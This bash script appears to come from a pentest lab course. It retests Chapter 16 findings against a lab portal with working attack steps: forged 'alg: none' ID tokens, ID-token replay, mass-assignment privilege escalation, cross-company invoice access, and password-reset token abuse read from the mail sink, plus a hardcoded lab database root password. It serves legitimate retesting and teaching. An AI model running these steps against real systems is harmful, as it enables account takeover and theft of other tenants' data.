#!/bin/bash
# retest.sh: tries the attack behind each of Chapter 16's findings
# again and says whether it still works. Run it from corvane-lab/lab
# on your computer (it needs Kali, the mail sink and the database):
#   ../scripts/ch16/retest.sh
# It cleans up after itself: users it creates are deactivated, and
# Ben's password is set back. LAB ONLY.
K() { docker exec -w /root/ch16 kali bash -c "$1"; }
P=https://portal.corvane.example
CA=3c9d8e7f-2a1b-4c5d-8e9f-0a1b2c3d4e5f
ISS=https://login.lab.test/7f3a2c1e-5b4d-4e8f-9a6b-1c2d3e4f5a6b/v2.0
run=$(date +%s)
report() {  # report ID "what" OPEN|FIXED "evidence"
  printf '%-4s %-36s %-6s %s\n' "$1" "$2" "$3" "$4"; }

# F25: an unsigned ID token ("alg": "none") made from nothing
r=$(K "./callback.sh \$(./jwt.py none - iss=$ISS aud=$CA exp=4102444800 \
  preferred_username=pentest.support@corvane.example \
  roles='[\"Portal.Support\"]')")
[ "${r%% *}" = 302 ] && s=OPEN || s=FIXED
report F25 "unsigned ID token accepted" $s "${r%% *}"

# F26: a real ID token, used again with a new state
K "./oidc-signin.py support.json > /dev/null"
r=$(K "./callback.sh \$(cat id_token.txt)")
[ "${r%% *}" = 302 ] && s=OPEN || s=FIXED
report F26 "ID token replayed (nonce)" $s "${r%% *}"

# F27: a customer admin sets role and customer_id on a new user
K "curl -s -o /dev/null -c alice.jar -H 'Content-Type: application/json' \
  -d @alice.json $P/api/login"
r=$(K "curl -s -b alice.jar -H 'Content-Type: application/json' -d \
  '{\"name\": \"Retest\", \"email\": \"retest-$run-r@pentest-a.example\",
    \"role\": \"support\"}' $P/api/company/users")
echo "$r" | grep -q '"role":"support"' && s=OPEN || s=FIXED
report F27a "customer admin creates support" $s \
  "$(echo "$r" | grep -o '"role":"[a-z]*"\|"error":"[^"]*"')"
r=$(K "curl -s -b alice.jar -H 'Content-Type: application/json' -d \
  '{\"name\": \"Retest\", \"email\": \"retest-$run-c@pentest-a.example\",
    \"customer_id\": 90002}' $P/api/company/users")
echo "$r" | grep -q '"customer_id":90002' && s=OPEN || s=FIXED
report F27b "customer admin adds user to B" $s \
  "$(echo "$r" | grep -o '"customer_id":[0-9]*\|"error":"[^"]*"')"

# F28: Ben (Company B) asks for Company A's invoice 1041
K "curl -s -o /dev/null -c ben.jar -H 'Content-Type: application/json' \
  -d @ben.json $P/api/login"
r=$(K "curl -s -o /dev/null -b ben.jar -w '%{http_code}' \
  $P/api/invoices/1041/pdf")
[ "$r" = 302 ] && s=OPEN || s=FIXED
report F28 "invoice of another company" $s "$r"

# F30: two reset links for Ben; use the first; is Ben's old session
# still signed in, and does the second link still work?
for i in 1 2; do K "curl -s -o /dev/null -H 'Content-Type: application/json' \
  -d '{\"email\": \"ben.user@pentest-b.example\"}' $P/api/password-reset"; done
sleep 1
toks=$(docker exec portal-mail sh -c 'for f in $(ls /srv/mail |
  grep ben.user | tail -2); do grep -o "token=[0-9a-f]*" /srv/mail/$f |
  cut -d= -f2; done')
t1=$(echo "$toks" | head -1); t2=$(echo "$toks" | tail -1)
confirm() { K "curl -s -o /dev/null -w '%{http_code}' -H \
  'Content-Type: application/json' -d '{\"token\": \"$1\",
  \"password\": \"$2\"}' $P/api/password-reset/confirm"; }
confirm "$t1" "Retest-Changed-$run" > /dev/null
r=$(K "curl -s -o /dev/null -b ben.jar -w '%{http_code}' $P/api/me")
[ "$r" = 200 ] && s=OPEN || s=FIXED
report F30a "session survives a reset" $s "$r"
r=$(confirm "$t2" "Lab-PentestB-User-1")
[ "$r" = 200 ] && s=OPEN || s=FIXED
report F30b "older reset link still works" $s "$r"

# Clean up: Ben's password back as it was, retest users deactivated.
if [ "$r" != 200 ]; then
  K "curl -s -o /dev/null -H 'Content-Type: application/json' \
    -d '{\"email\": \"ben.user@pentest-b.example\"}' $P/api/password-reset"
  sleep 1
  t3=$(docker exec portal-mail sh -c 'f=$(ls /srv/mail | grep ben.user |
    tail -1); grep -o "token=[0-9a-f]*" /srv/mail/$f | cut -d= -f2')
  confirm "$t3" "Lab-PentestB-User-1" > /dev/null
fi
docker exec portal-db mariadb -uroot -pcorvane-lab-root portal -e \
  "UPDATE users SET active = 0 WHERE email LIKE 'retest-$run-%'"
